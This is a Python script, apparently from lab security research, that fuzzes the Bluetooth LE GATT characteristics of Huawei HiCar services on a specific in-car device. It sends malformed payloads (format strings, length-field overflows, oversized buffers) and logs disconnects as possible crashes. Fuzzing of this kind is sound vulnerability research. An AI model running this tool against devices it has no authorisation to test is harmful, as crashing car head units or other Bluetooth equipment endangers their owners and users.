#!/usr/bin/env python3
"""
hicar_gatt_fuzz.py - HiCar BLE GATT Fuzzer

Target: MAYTON_Pro2-3C48 HiCar service (FE35/FE36)
Run on: Kali lab box

Usage:
    python3 hicar_gatt_fuzz.py [BLE_MAC]
    python3 hicar_gatt_fuzz.py 14:85:54:03:1F:B6

Requires: bluepy (apt install python3-bluepy)
"""

import struct
import time
import os
import sys
import argparse
from datetime import datetime

try:
    from bluepy.btle import Peripheral, BTLEException, Scanner
except ImportError:
    print("ERROR: bluepy not installed. Run: sudo apt install python3-bluepy")
    sys.exit(1)

# Configuration
DEFAULT_BLE_MAC = "14:85:54:03:1F:B6"  # May differ from BR/EDR MAC
HICAR_FE35 = "0000fe35-0000-1000-8000-00805f9b34fb"
HICAR_FE36 = "0000fe36-0000-1000-8000-00805f9b34fb"

# Logging
LOG_FILE = None

def log(msg, level="INFO"):
    """Log with timestamp"""
    timestamp = datetime.now().strftime("%H:%M:%S.%f")[:-3]
    line = f"[{timestamp}] [{level}] {msg}"
    print(line, flush=True)
    if LOG_FILE:
        LOG_FILE.write(line + "\n")
        LOG_FILE.flush()

def gen_payloads():
    """Generate fuzz payloads for GATT writes"""
    payloads = []

    # === Size variations ===
    payloads.append((b"", "empty"))
    payloads.append((b"\x00", "single_null"))
    payloads.append((b"\x00" * 20, "null_x20"))
    payloads.append((b"\x00" * 50, "null_x50"))
    payloads.append((b"\x00" * 100, "null_x100"))
    payloads.append((b"\x00" * 200, "null_x200"))
    payloads.append((b"\x00" * 512, "null_x512"))

    # === Binary patterns ===
    payloads.append((b"\xff" * 20, "0xff_x20"))
    payloads.append((b"\xff" * 100, "0xff_x100"))
    payloads.append((b"\xff" * 512, "0xff_x512"))
    payloads.append((bytes(range(256)), "byte_range_0_255"))
    payloads.append((bytes(range(255, -1, -1)), "byte_range_255_0"))
    payloads.append((os.urandom(20), "random_20"))
    payloads.append((os.urandom(50), "random_50"))
    payloads.append((os.urandom(100), "random_100"))
    payloads.append((os.urandom(200), "random_200"))
    payloads.append((os.urandom(512), "random_512"))

    # === Integer values (little-endian) ===
    payloads.append((struct.pack("<I", 0xFFFFFFFF), "u32_max"))
    payloads.append((struct.pack("<I", 0x00000000), "u32_zero"))
    payloads.append((struct.pack("<I", 0x80000000), "u32_signbit"))
    payloads.append((struct.pack("<I", 0x7FFFFFFF), "i32_max"))
    payloads.append((struct.pack("<H", 0xFFFF) * 10, "u16_max_x10"))
    payloads.append((struct.pack("<Q", 0xFFFFFFFFFFFFFFFF), "u64_max"))
    payloads.append((struct.pack("<I", 0x41414141), "u32_AAAA"))

    # === Format strings (if parsed as string) ===
    payloads.append((b"%s%s%s%s", "fmt_s"))
    payloads.append((b"%n%n%n%n", "fmt_n"))
    payloads.append((b"%s%s%s%s%n%n%n%n", "fmt_sn"))
    payloads.append((b"%x" * 50, "fmt_x_x50"))
    payloads.append((b"AAAA%08x.%08x.%08x.%08x", "fmt_AAAA_08x"))
    payloads.append((b"%p" * 20, "fmt_p_x20"))

    # === Length field attacks ===
    payloads.append((struct.pack("<B", 0x00), "len_0"))
    payloads.append((struct.pack("<B", 0xFF), "len_255"))
    payloads.append((struct.pack("<H", 0x0000), "len16_0"))
    payloads.append((struct.pack("<H", 0xFFFF), "len16_max"))
    payloads.append((struct.pack("<BH", 0x01, 0x0000), "type1_len0"))
    payloads.append((struct.pack("<BH", 0x01, 0xFFFF), "type1_lenmax"))
    payloads.append((struct.pack("<BH", 0xFF, 0xFFFF), "typemax_lenmax"))
    payloads.append((struct.pack("<BHB", 0x01, 0x0001, 0x41), "type1_len1_A"))
    payloads.append((struct.pack("<BH", 0x01, 0x0100) + b"A" * 256, "type1_len256_overflow"))

    # === Protocol guesses ===
    payloads.append((b"\x00\x00\x00\x00", "zeros_4"))
    payloads.append((b"\x01\x00\x00\x00", "cmd_1"))
    payloads.append((b"\x02\x00\x00\x00", "cmd_2"))
    payloads.append((b"\x03\x00\x00\x00", "cmd_3"))
    payloads.append((b"\x00\x01\x00\x00", "cmd_256"))
    payloads.append((b"\xff\xff\xff\xff", "cmd_ffffffff"))
    payloads.append((b"HiCar", "str_HiCar"))
    payloads.append((b"HUAWEI", "str_HUAWEI"))
    payloads.append((b"hicar\x00", "str_hicar_null"))
    payloads.append((b"\x00HiCar\x00", "str_null_hicar_null"))

    # === Large payloads ===
    payloads.append((b"A" * 23, "A_x23_ATT_MTU"))
    payloads.append((b"A" * 244, "A_x244_BLE_max"))
    payloads.append((b"A" * 512, "A_x512"))
    payloads.append((b"A" * 1024, "A_x1024"))

    # === Boundary values ===
    payloads.append((b"\x00" * 23, "null_x23_ATT_MTU"))
    payloads.append((b"\x00" * 24, "null_x24"))
    payloads.append((b"\x00" * 255, "null_x255"))
    payloads.append((b"\x00" * 256, "null_x256"))

    # === Mixed patterns ===
    payloads.append((b"\x00\xff" * 50, "alt_00ff_x50"))
    payloads.append((b"\xff\x00" * 50, "alt_ff00_x50"))
    payloads.append((b"A" * 100 + b"\x00" * 100, "A100_null100"))

    return payloads

def scan_for_device(target_mac=None, timeout=10):
    """Scan for BLE devices"""
    log("Scanning for BLE devices...")
    try:
        scanner = Scanner()
        devices = scanner.scan(timeout)

        found = []
        for dev in devices:
            name = dev.getValueText(9) or dev.getValueText(8) or "Unknown"
            log(f"  Found: {dev.addr} ({name}) RSSI={dev.rssi}")
            if target_mac and dev.addr.lower() == target_mac.lower():
                found.append(dev)

        return found
    except Exception as e:
        log(f"Scan failed: {e}", "ERROR")
        return []

def enumerate_services(dev):
    """Enumerate all GATT services and characteristics"""
    log("Enumerating services...")
    services = dev.getServices()

    service_map = {}
    for svc in services:
        svc_uuid = str(svc.uuid)
        log(f"  Service: {svc_uuid}")
        chars = svc.getCharacteristics()
        char_list = []
        for char in chars:
            props = char.propertiesToString()
            log(f"    Char: {char.uuid} Handle=0x{char.getHandle():04x} Props={props}")
            char_list.append(char)
        service_map[svc_uuid] = char_list

    return service_map

def fuzz_characteristic(dev, char, payloads, reconnect_func):
    """Fuzz a single characteristic"""
    char_uuid = str(char.uuid)
    handle = char.getHandle()
    props = char.propertiesToString()

    log(f"Fuzzing: {char_uuid}")
    log(f"  Handle: 0x{handle:04x}")
    log(f"  Properties: {props}")

    can_write = "WRITE" in props.upper()
    can_read = "READ" in props.upper()

    if not can_write:
        log("  Skipping - no write support")
        return True

    for i, (payload, desc) in enumerate(payloads):
        try:
            # Write payload
            log(f"  [{i:03d}] {desc}: {len(payload)} bytes", "FUZZ")

            try:
                # Try write without response first (faster)
                char.write(payload, withResponse=False)
            except:
                try:
                    # Fall back to write with response
                    char.write(payload, withResponse=True)
                except BTLEException as e:
                    log(f"  [{i:03d}] Write failed: {e}", "WARN")

            time.sleep(0.05)  # Small delay between writes

            # Try to read response if supported
            if can_read:
                try:
                    resp = char.read()
                    if resp:
                        log(f"  [{i:03d}] Response: {resp.hex()[:40]}...")
                except:
                    pass

        except BTLEException as e:
            error_str = str(e).lower()
            if "disconnected" in error_str or "not connected" in error_str:
                log(f"  [{i:03d}] DISCONNECT - possible crash! Payload: {desc}", "CRASH")
                log(f"  Payload hex: {payload.hex()}", "CRASH")

                # Try to reconnect
                time.sleep(1)
                try:
                    dev = reconnect_func()
                    if dev:
                        log("  Reconnected", "INFO")
                        # Re-get the characteristic
                        return False  # Signal to restart
                    else:
                        log("  Reconnect failed - device may be crashed", "CRASH")
                        return None
                except:
                    log("  Reconnect failed", "CRASH")
                    return None
            else:
                log(f"  [{i:03d}] Error: {e}", "WARN")

        except Exception as e:
            log(f"  [{i:03d}] Exception: {e}", "ERROR")

    return True

def main():
    global LOG_FILE

    parser = argparse.ArgumentParser(description="HiCar BLE GATT Fuzzer")
    parser.add_argument("mac", nargs="?", default=DEFAULT_BLE_MAC,
                        help=f"Target BLE MAC address (default: {DEFAULT_BLE_MAC})")
    parser.add_argument("-o", "--output", default="hicar_fuzz.log",
                        help="Log file path")
    parser.add_argument("-s", "--scan", action="store_true",
                        help="Scan for BLE devices first")
    parser.add_argument("--fe35-only", action="store_true",
                        help="Only fuzz FE35 service")
    parser.add_argument("--fe36-only", action="store_true",
                        help="Only fuzz FE36 service")
    args = parser.parse_args()

    # Open log file
    LOG_FILE = open(args.output, "w")

    log("=" * 60)
    log("HiCar BLE GATT Fuzzer")
    log("=" * 60)
    log(f"Target MAC: {args.mac}")
    log(f"Log file: {args.output}")
    log("")

    # Generate payloads
    payloads = gen_payloads()
    log(f"Generated {len(payloads)} payloads")
    log("")

    # Scan if requested
    if args.scan:
        scan_for_device(args.mac)
        log("")

    # Connect
    def connect():
        log(f"Connecting to {args.mac}...")
        try:
            dev = Peripheral(args.mac, "public")
            log("Connected!")
            return dev
        except BTLEException as e:
            log(f"Connection failed (public): {e}", "WARN")
            try:
                log("Trying random address type...")
                dev = Peripheral(args.mac, "random")
                log("Connected!")
                return dev
            except BTLEException as e2:
                log(f"Connection failed (random): {e2}", "ERROR")
                return None

    dev = connect()
    if not dev:
        log("Cannot connect to device", "ERROR")
        sys.exit(1)

    # Enumerate services
    log("")
    service_map = enumerate_services(dev)
    log("")

    # Check for HiCar services
    has_fe35 = HICAR_FE35 in service_map
    has_fe36 = HICAR_FE36 in service_map

    log(f"FE35 service present: {has_fe35}")
    log(f"FE36 service present: {has_fe36}")
    log("")

    if not has_fe35 and not has_fe36:
        log("No HiCar services found! Device may not be advertising HiCar.", "ERROR")
        log("Try triggering HiCar mode with a Huawei phone nearby.", "ERROR")
        dev.disconnect()
        sys.exit(1)

    # Fuzz FE35
    if has_fe35 and not args.fe36_only:
        log("=" * 40)
        log("Fuzzing FE35 Service")
        log("=" * 40)
        for char in service_map[HICAR_FE35]:
            result = fuzz_characteristic(dev, char, payloads, connect)
            if result is None:
                log("Device appears crashed - stopping", "CRASH")
                break
            elif result is False:
                dev = connect()
                if not dev:
                    break
        log("")

    # Fuzz FE36
    if has_fe36 and not args.fe35_only:
        log("=" * 40)
        log("Fuzzing FE36 Service")
        log("=" * 40)
        for char in service_map.get(HICAR_FE36, []):
            result = fuzz_characteristic(dev, char, payloads, connect)
            if result is None:
                log("Device appears crashed - stopping", "CRASH")
                break
            elif result is False:
                dev = connect()
                if not dev:
                    break
        log("")

    # Cleanup
    try:
        dev.disconnect()
    except:
        pass

    log("=" * 60)
    log("Fuzzing complete")
    log("=" * 60)

    LOG_FILE.close()

if __name__ == "__main__":
    main()
